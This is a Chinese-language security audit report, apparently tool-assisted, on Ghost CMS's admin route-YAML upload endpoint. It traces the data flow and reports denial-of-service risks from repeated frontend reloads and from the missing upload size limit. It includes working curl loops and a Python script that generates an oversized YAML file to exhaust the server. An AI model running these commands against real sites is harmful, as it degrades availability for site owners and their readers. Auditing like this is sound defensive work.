# 接口审计报告

## 1. 审计入口
- 审计函数：`api.settings.upload`
- 路由/URL：`POST /ghost/api/admin/settings/routes/yaml`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):80
  - [ghost/core/core/server/api/endpoints/settings.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/settings.js):150
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `routes` | multipart/form-data | YAML 文件 | 是 | 路由使用 `upload.validation({type:'routes'})` |
| 文件名 | `frame.file.originalname` | 上传文件元数据 | string | 是 | 仅用于扩展名判断 |
| 文件内容 | `frame.file.path` | 临时文件 | bytes / text | 是 | 进入 YAML 解析与前台 reload 链路 |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 不在 `settings POST` allowlist 中 |

## 3. 数据流分析

1. 路由定义位于 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):80，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('routes')`
   - `apiMw.upload.validation({type: 'routes'})`
   - `http(api.settings.upload)`
2. `upload.single()` 将 YAML 写入 `/tmp`；`upload.validation({type:'routes'})` 仅校验 MIME 和扩展名，没有 `fileSize` 限制。
3. 控制器 [ghost/core/core/server/api/endpoints/settings.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/settings.js):150 直接调用 `routeSettings.api.setFromFilePath(frame.file.path)`，随后同步路由 hash。
4. `setFromFilePath()` 位于 [ghost/core/core/server/services/route-settings/route-settings.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/route-settings/route-settings.js):85：
   - 备份当前 `routes.yaml`
   - 覆盖写入新文件
   - `urlService.resetGenerators()`
   - 调用 `bridge.reloadFrontend()`
   - 若失败则恢复备份并再次 reload
   - 最后最多轮询 5 次等待前台恢复
5. reload 过程中，`SettingsLoader.loadSettings()` 会读取新文件并调用 [ghost/core/core/server/services/route-settings/yaml-parser.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/route-settings/yaml-parser.js) 和 [ghost/core/core/server/services/route-settings/validate.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/route-settings/validate.js) 完成 YAML 解析与结构校验。

## 4. 漏洞列表

### 漏洞 1: 路由上传会触发前台 reload，存在可重复利用的管理面 DoS 链路
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  每次上传 `routes.yaml` 都会调用 `bridge.reloadFrontend()` 并重建 URL 生成器。攻击者若持有后台会话或 staff token，可持续上传任意合法或近似合法 YAML，反复触发前台重载和恢复逻辑，导致站点持续抖动甚至不可用。
- 漏洞触发数据流：
  `POST /settings/routes/yaml` -> `setFromFilePath()` 备份并覆盖 `routes.yaml` -> `urlService.resetGenerators()` -> `bridge.reloadFrontend()` -> 失败时恢复备份并再次 reload。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/settings/routes/yaml HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  [一个语法合法的 routes.yaml]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  while true; do
    curl -s -X POST 'https://target/ghost/api/admin/settings/routes/yaml' \
      -H 'Authorization: Ghost STAFF_TOKEN' \
      -F 'routes=@/tmp/routes.yaml;type=application/yaml' > /dev/null
  done
  ```
- 影响：
  可造成前台频繁 reload、短时不可用或稳定性下降。
- 利用前提：
  需要后台会话或 staff token。
- 现有防护：
  失败时会回滚到备份配置。
- 绕过/失败原因分析：
  回滚能降低持久破坏，但无法避免 reload 本身的可用性冲击。

### 漏洞 2: 缺少上传大小限制，存在大 YAML 解析与文件复制导致的资源消耗风险
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  路由层只检查文件类型，不限制大小。上传超大 YAML 时，文件会先落到 `/tmp`，随后被复制到 `content/settings/routes.yaml`，再进入 `js-yaml` 解析和结构校验。大文件会同时增加磁盘、内存和 CPU 成本。
- 漏洞触发数据流：
  超大 `routes` 文件 -> `multer` 写入 `/tmp` -> `setFromFilePath()` 复制到 settings 目录 -> `yaml.load()`/`validate()` -> frontend reload。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/settings/routes/yaml HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  [一个超大 YAML 文件]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  python3 - <<'PY' >/tmp/huge-routes.yaml
  print("routes:")
  for i in range(200000):
      print(f"  /p{i}/: home")
  PY

  curl -s -X POST 'https://target/ghost/api/admin/settings/routes/yaml' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'routes=@/tmp/huge-routes.yaml;type=application/yaml'
  ```
- 影响：
  可消耗 `/tmp`、settings 目录和 YAML 解析资源，影响后台稳定性。
- 利用前提：
  需要后台权限。
- 现有防护：
  结构校验会拒绝无效 YAML，但在解析与复制之后才生效。
- 绕过/失败原因分析：
  不需要绕过，资源消耗发生在失败返回之前。

### 漏洞 3: 配置内容直接影响运行时路由装配，异常复杂配置可放大前台路径处理成本
- 结论：待验证
- 漏洞等级：中
- 漏洞原理：
  `routes.yaml` 经 `validate()` 后会直接用于前台路由装配与 URL 生成器刷新。虽然校验器约束了基础结构，但对配置复杂度没有显式上限。大量自定义 route/collection/data 定义可能在 reload 后长期增加匹配与内容查询成本。
- 漏洞触发数据流：
  上传复杂 YAML -> `yaml.load()` -> `validate()` -> `bridge.reloadFrontend()` -> 新路由树投入运行。
- 漏洞触发 URL 参数构造：
  ```yaml
  routes:
    /r1/:
      template: home
    /r2/:
      template: home
  collections:
    /c1/:
      permalink: /{slug}/
      template: index
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X POST 'https://target/ghost/api/admin/settings/routes/yaml' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'routes=@/tmp/complex-routes.yaml;type=application/yaml'
  ```
- 影响：
  更偏配置型性能风险，需要结合运行态验证。
- 利用前提：
  需要后台权限。
- 现有防护：
  存在 YAML 语法和结构校验。
- 绕过/失败原因分析：
  复杂度问题不一定触发校验失败。

## 5. 待验证点
- 需要实测连续上传时前台 reload 对可用性的影响。
- 需要测量大 YAML 文件在 `yaml.load()` 和 `validate()` 中的资源消耗。
- 需要结合实际站点路由规模评估复杂配置的长期运行成本。

## 6. 结论
`POST /ghost/api/admin/settings/routes/yaml` 的主要风险是配置变更接口直接绑到前台 reload 链路，天然具备管理面 DoS 属性。再加上上传大小没有前置约束，这个接口的可用性风险明显高于一般的“配置上传”接口。
